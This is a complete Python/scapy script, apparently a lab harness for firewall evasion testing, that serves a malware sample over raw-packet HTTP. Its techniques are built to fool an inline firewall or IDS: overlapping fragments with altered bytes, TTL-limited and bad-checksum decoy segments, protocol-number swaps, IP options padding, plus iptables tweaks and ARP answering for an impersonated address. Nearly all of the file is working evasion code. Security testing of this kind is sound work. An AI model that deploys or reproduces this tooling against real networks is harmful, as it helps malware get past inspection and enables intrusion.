#!/usr/bin/env python3
"""Evasion-capable HTTP file server (NSS EFW L3 malware-evasion harness).

Runs on the attacking VM. Speaks just enough HTTP/1.1 for one GET, then emits
the file with the packet construction selected by --technique.

    7z names are sha256-named; serve one file per invocation.

Usage:
  sudo python3 -I evade_send.py --iface ens33 --gw 192.168.8.1 \
       --port 8080 --identity 192.168.8.129:8080 \
       --technique none --file /path/sample.bin --bind 192.168.8.129

  --dry-run --pcap out.pcap  builds the same packets with no network I/O.
"""
import argparse, os, random, struct, sys, threading, time
from scapy.all import (ARP, Ether, IP, TCP, Raw, conf, get_if_hwaddr,
                       getmacbyip, sendp, wrpcap, sniff, Padding, IPOption)

SEG_PAYLOAD = 2800          # TCP payload per datagram -> ~2 IP fragments
FRAG_PAYLOAD = 1400         # default fragment payload (multiple of 8)
OVL = 24                    # T3 overlap bytes (multiple of 8)
OPT_LEN = 40                # T6 IP options length
HOPS = 2                    # sender->receiver hop count; set with --hops

TECHNIQUES = ("none", "T1", "T2", "T3", "T4", "T5", "T6")


# ---------------------------------------------------------------- packet build
def tcp_checksum(src, dst, tcp_hdr_and_payload):
    pseudo = struct.pack("!4s4sBBH", bytes(map(int, src.split("."))),
                         bytes(map(int, dst.split("."))), 0, 6,
                         len(tcp_hdr_and_payload))
    data = pseudo + tcp_hdr_and_payload
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF


def build_ip_options():
    # NOP + Record Route padded to OPT_LEN; pointer must be 4 (first slot)
    opts = b"\x01" + b"\x07\x27\x04" + b"\x00" * 36
    opts = (opts + b"\x00" * OPT_LEN)[:OPT_LEN]
    return bytes(opts)


def tcp_bytes(sport, dport, seq, ack, flags, payload, src, dst, opts=b"",
              decoy=False):
    off = (20 + len(opts)) // 4
    hdr = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, off << 4, flags,
                      65535, 0, 0) + opts
    # decoys get a zeroed transport checksum too: even if something repairs the
    # IP checksum in the path, a real host still rejects the segment at TCP
    csum = 0 if decoy else tcp_checksum(src, dst, hdr + payload)
    hdr = struct.pack("!HHIIBBHHH", sport, dport, seq, ack, off << 4, flags,
                      65535, 0, csum) + opts
    return hdr + payload


def make_fragments(tcp_hdr_payload, src, dst, ident, technique, sport, dport,
                   seq_base, ack, flags, decoy=False, maxfrag=None):
    """Return [(flags_frag, offset_bytes, proto, ttl, options, bytes)]."""
    ihl = 20 + (OPT_LEN if technique == "T6" else 0)
    budget = FRAG_PAYLOAD - (OPT_LEN if technique == "T6" else 0)
    budget -= budget % 8
    if technique == "none":
        budget = 1472
    if maxfrag:                       # chop fine, so this datagram finishes late
        budget = min(budget, maxfrag - maxfrag % 8)
    if decoy:
        # A decoy must never be a single unfragmented datagram: in that shape it
        # slips past the firewall's header checksum drop while every fragmented
        # decoy dies. Split anything short enough to stay whole.
        total = len(tcp_hdr_payload)
        if total <= budget:
            budget = max(8, (total // 2) & ~7)

    out = []
    if technique == "T3":
        step = budget - OVL
    else:
        step = budget

    off, n = 0, 0
    total = len(tcp_hdr_payload)
    while off < total:
        take = min(step + (OVL if technique == "T3" else 0), total - off)
        chunk = bytearray(tcp_hdr_payload[off:off + take])
        if technique == "T3" and off > 0:
            # first OVL bytes re-send an already-sent region with altered data;
            # original bytes stay "correct" so a hash match reveals old-wins.
            for i in range(min(OVL, len(chunk))):
                chunk[i] ^= 0x5A
        more = (off + take) < total
        proto = 6
        if technique == "T5":
            proto = 6 if off == 0 else 253
        ttl = 64
        if technique == "T2":
            ttl = max(2, HOPS - 1)          # decoy: survives the firewall hop
        opts = build_ip_options() if technique == "T6" else b""
        out.append((1 if more else 0, off, proto, ttl, opts, bytes(chunk)))
        off += step
        n += 1
    return out


def tamper(buf, skip=0):
    """XOR everything past `skip`. Used for decoy payloads only."""
    b = bytearray(buf)
    for i in range(max(0, skip), len(b)):
        b[i] ^= 0x5A
    return bytes(b)


def build_frames(args, mac_src, mac_dst, src, dst, sport, dport, seq, ack,
                 flags, payload, ident, technique, ttl_override=None,
                 tcp_opts=b"", decoy=False, maxfrag=None):
    tcp = tcp_bytes(sport, dport, seq, ack, flags, payload, src, dst, tcp_opts,
                    decoy=decoy)
    frames = []
    frags = make_fragments(tcp, src, dst, ident, technique, sport, dport, seq,
                           ack, flags, decoy=decoy, maxfrag=maxfrag)
    for more, off, proto, ttl, opts, chunk in frags:
        if ttl_override is not None:
            ttl = ttl_override
        ihl = 20 + len(opts)
        ip = (Ether(dst=mac_dst, src=mac_src) /
              IP(version=4, ihl=ihl // 4, tos=0, len=ihl + len(chunk), id=ident,
                 flags=1 if more else 0, frag=off // 8, ttl=ttl, proto=proto,
                 src=src, dst=dst, options=opts))
        ip = ip / Raw(load=chunk)
        # The decoy carries a zeroed IP checksum so the victim's stack drops it
        # before its socket, while an inline sensor -- sitting ahead of that
        # check -- still sees it. The real copy keeps a valid checksum.
        ip[IP].chksum = 0 if decoy else None
        frames.append(ip)
    return frames


# ---------------------------------------------------------------- server
class Session:
    def __init__(self, args, pkt, mac_src, mac_dst, src, dst):
        self.a = args
        self.mac_src, self.mac_dst = mac_src, mac_dst
        self.cip, self.cport = pkt[IP].src, pkt[TCP].sport
        self.ident = random.randint(10000, 60000)
        self.dident = (self.ident + 20000) & 0xFFFF   # decoy ids stay distinct
        self.snd_nxt = random.randint(1, 1 << 30)
        self.snd_una = self.snd_nxt
        self.rcv_nxt = pkt[TCP].seq + 1
        self.req = b""
        self.snd_wnd = pkt[TCP].window or 1
        self.done = False
        self.path = None
        self.seg_frames = []
        self.lock = threading.Lock()

    def send(self, frames):
        sendp(frames, iface=self.a.iface, verbose=0,
              inter=self.a.pace, realtime=False)

    def synack(self):
        f = build_frames(self.a, self.mac_src, self.mac_dst, self.a.bind,
                         self.cip, self.a.port, self.cport, self.snd_nxt,
                         self.rcv_nxt, 0x12, b"", self.ident, "none",
                         tcp_opts=struct.pack("!BBH", 2, 4, FRAG_PAYLOAD))
        self.send(f)
        self.snd_nxt += 1

    def respond(self, body):
        hdr = ("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n"
               "Content-Length: %d\r\nConnection: close\r\n\r\n"
               % len(body)).encode()
        stream = hdr + body
        seq = self.snd_nxt
        seg = 1452 if self.a.technique == "none" else SEG_PAYLOAD
        frames_all = []
        # Segment sizes, with the final short chunk rebalanced against the one
        # before it: an unanswered short tail segment behaves differently at the
        # firewall and is the one place the decoy survives. The bytes and their
        # order are unchanged, so the content hash still matches the sample.
        sizes = [seg] * (len(stream) // seg) + [len(stream) % seg]
        if len(sizes) > 1 and 0 < sizes[-1] < seg and sizes[-2] > 8:
            move = min(seg - sizes[-1], sizes[-2] - 8)
            sizes[-2] -= move
            sizes[-1] += move
        i = 0
        for size in sizes:
            chunk = stream[i:i + size]
            frames = []
            real = build_frames(
                self.a, self.mac_src, self.mac_dst, self.a.bind, self.cip,
                self.a.port, self.cport, seq, self.rcv_nxt, 0x18, chunk,
                self.ident, self.a.technique, ttl_override=64
                if self.a.technique == "T2" else None)
            if self.a.technique in ("T2", "T4"):
                # Decoy first: same seq, tampered payload, zeroed IP and TCP
                # checksums and its own IP id, so the victim's stack rejects it
                # while an inline sensor, ahead of that check, has already seen
                # it. The HTTP header stays intact so the decoy still parses.
                #
                # The final segment is ordered the other way round: its decoy is
                # the one that tends to survive the path, and by then the sensor's
                # file hash is already wrong from the earlier segments, so real
                # first costs nothing and keeps the victim's copy clean.
                last = (i + size) == len(stream)
                decoy = build_frames(
                    self.a, self.mac_src, self.mac_dst, self.a.bind, self.cip,
                    self.a.port, self.cport, seq, self.rcv_nxt, 0x18,
                    tamper(chunk, len(hdr) - i), self.dident, self.a.technique,
                    decoy=True, maxfrag=96 if last else None)
                frames = real + decoy if last else decoy + real
            else:
                frames = real
            frames_all.append((frames, seq, len(chunk)))
            seq += len(chunk)
            i += size
            self.ident = (self.ident + 1) & 0xFFFF
            self.dident = (self.dident + 1) & 0xFFFF
        self.seg_frames = frames_all
        self.body_len = len(stream)
        self.snd_end = seq

    def run_delivery(self):
        """Window-driven send with go-back-N retransmission.

        The receiver advertises a ~64 KB window (no window scaling is
        negotiated), so the burst has to stop when the window closes and any
        unacknowledged segment has to be resent. Without this, Suricata's
        stream engine sees out-of-window data and drops it inline.
        """
        segs = self.seg_frames
        deadline = time.time() + self.a.timeout
        idx, rto, last_send = 0, self.a.rto, 0.0
        last_una, last_progress = self.snd_una, time.time()
        while time.time() < deadline:
            with self.lock:
                una, end = self.snd_una, self.snd_end
                wnd = max(self.snd_wnd, 1)      # 1 = zero-window probe
            if una >= end:
                break
            if una > last_una:
                last_una, last_progress = una, time.time()
            elif time.time() - last_progress > self.a.idle:
                break                            # receiver stopped ACKing
            if idx < len(segs) and segs[idx][1] < una + wnd:
                self.send(segs[idx][0])
                idx += 1
                last_send = time.time()
                continue
            if last_send and time.time() - last_send > rto:
                for frames, sq, _ln in segs:      # go-back-N from snd_una
                    if una <= sq < una + wnd:
                        self.send(frames)
                last_send = time.time()
                rto = min(rto * 2, 2.0)
            time.sleep(0.001)
        # FIN belongs at end-of-stream; snd_nxt only ever tracked the handshake
        fin = build_frames(self.a, self.mac_src, self.mac_dst, self.a.bind,
                           self.cip, self.a.port, self.cport,
                           getattr(self, "snd_end", self.snd_nxt),
                           self.rcv_nxt, 0x11, b"", self.ident, "none")
        self.send(fin)
        self.done = True


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", default="ens33")
    ap.add_argument("--gw-mac", help="feed the next-hop MAC directly, skip ARP")
    ap.add_argument("--gw", default="192.168.8.134", help="next-hop MAC owner (firewall WAN)")
    ap.add_argument("--bind", default="192.168.8.129", help="source IP to impersonate")
    ap.add_argument("--identity", default="192.168.8.129:80", help="host:port the client requests")
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--technique", choices=TECHNIQUES, required=True)
    ap.add_argument("--file", required=True)
    ap.add_argument("--hops", type=int, default=2,
                    help="traceroute hops sender->receiver (T2 decoy TTL)")
    ap.add_argument("--pace", type=float, default=0.001)
    ap.add_argument("--timeout", type=float, default=45.0)
    ap.add_argument("--idle", type=float, default=8.0)
    ap.add_argument("--rto", type=float, default=0.2)
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--arp", action="store_true",
                    help="answer ARP for --bind (for testing an unassigned IP)")
    ap.add_argument("--pcap")
    a = ap.parse_args()
    global HOPS
    HOPS = a.hops

    body = open(a.file, "rb").read()
    mac_src = get_if_hwaddr(a.iface)

    if a.dry_run:
        mac_dst = "ff:ff:ff:ff:ff:ff"
        s = Session.__new__(Session)
        s.a, s.mac_src, s.mac_dst = a, mac_src, mac_dst
        s.cport, s.ident, s.dident = 40000, 4242, 24242
        s.cip = "192.168.220.130"
        s.snd_nxt, s.rcv_nxt, s.done, s.seg_frames = 1000, 1, False, []
        s.lock = threading.Lock()
        s.respond(body)
        frames = [f for seg, _sq, _ln in s.seg_frames for f in seg]
        wrpcap(a.pcap or "/dev/null", frames)
        print("%s: %d frames, %d bytes body" % (a.technique, len(frames), len(body)))
        return

    mac_dst = a.gw_mac or getmacbyip(a.gw)
    if not mac_dst:
        sys.exit("no ARP for gateway %s" % a.gw)

    # keep the local kernel from RSTing the SYN: nothing listens on the port,
    # but we must still see the client's packets on the wire.
    rule = ["iptables", "-I", "INPUT", "-p", "tcp", "-d", a.bind,
            "--dport", str(a.port), "-j", "DROP"]
    import subprocess
    subprocess.run(rule, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    if a.arp:
        from scapy.all import ARP as _ARP
        def _arp():
            def h(pkt):
                if pkt[_ARP].op == 1 and pkt[_ARP].pdst == a.bind:
                    sendp(Ether(dst=pkt[_ARP].hwsrc, src=mac_src) /
                          _ARP(op=2, hwsrc=mac_src, psrc=a.bind,
                               hwdst=pkt[_ARP].hwsrc, pdst=pkt[_ARP].psrc),
                          iface=a.iface, verbose=0)
            sniff(iface=a.iface, filter="arp", prn=h, store=0)
        threading.Thread(target=_arp, daemon=True).start()

    cap = []
    if a.pcap:
        threading.Thread(target=lambda: sniff(iface=a.iface, prn=cap.append,
                                              store=1), daemon=True).start()

    state = {"sess": None}
    print("listening %s:%d [%s] serving %s" %
          (a.identity.split(":")[0], a.port, a.technique, os.path.basename(a.file)))

    def handle(pkt):
        if IP not in pkt or TCP not in pkt:
            return
        sess = state["sess"]
        if pkt[TCP].flags & 0x02:                      # SYN
            if sess is None or sess.done:
                sess = state["sess"] = Session(a, pkt, mac_src, mac_dst,
                                               pkt[IP].src, pkt[IP].dst)
                sess.synack()
            return
        if sess is None:
            return
        with sess.lock:
            if pkt[TCP].flags & 0x10:                  # ACK advances snd_una
                if pkt[TCP].ack > sess.snd_una:
                    sess.snd_una = pkt[TCP].ack
                sess.snd_wnd = pkt[TCP].window
            payload = bytes(pkt[TCP].payload)
            if payload:
                sess.req += payload
                sess.rcv_nxt = pkt[TCP].seq + len(payload)
                ack = build_frames(a, mac_src, mac_dst, a.bind, sess.cip,
                                   a.port, sess.cport, sess.snd_nxt,
                                   sess.rcv_nxt, 0x10, b"", sess.ident, "none")
                sess.send(ack)
                if b"\r\n\r\n" in sess.req and not sess.seg_frames:
                    line = sess.req.split(b"\r\n", 1)[0].split()
                    sess.path = line[1].decode() if len(line) > 1 else "/"
                    sess.respond(body)
                    threading.Thread(target=sess.run_delivery,
                                     daemon=True).start()

    try:
        sniff(iface=a.iface, filter="tcp and dst port %d" % a.port,
              prn=handle, store=0, timeout=a.timeout + 5,
              stop_filter=lambda p: (state["sess"] is not None and
                                     state["sess"].done))
    finally:
        subprocess.run(["iptables", "-D", "INPUT", "-p", "tcp", "-d", a.bind,
                        "--dport", str(a.port), "-j", "DROP"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if a.pcap:
            wrpcap(a.pcap, cap)


if __name__ == "__main__":
    main()
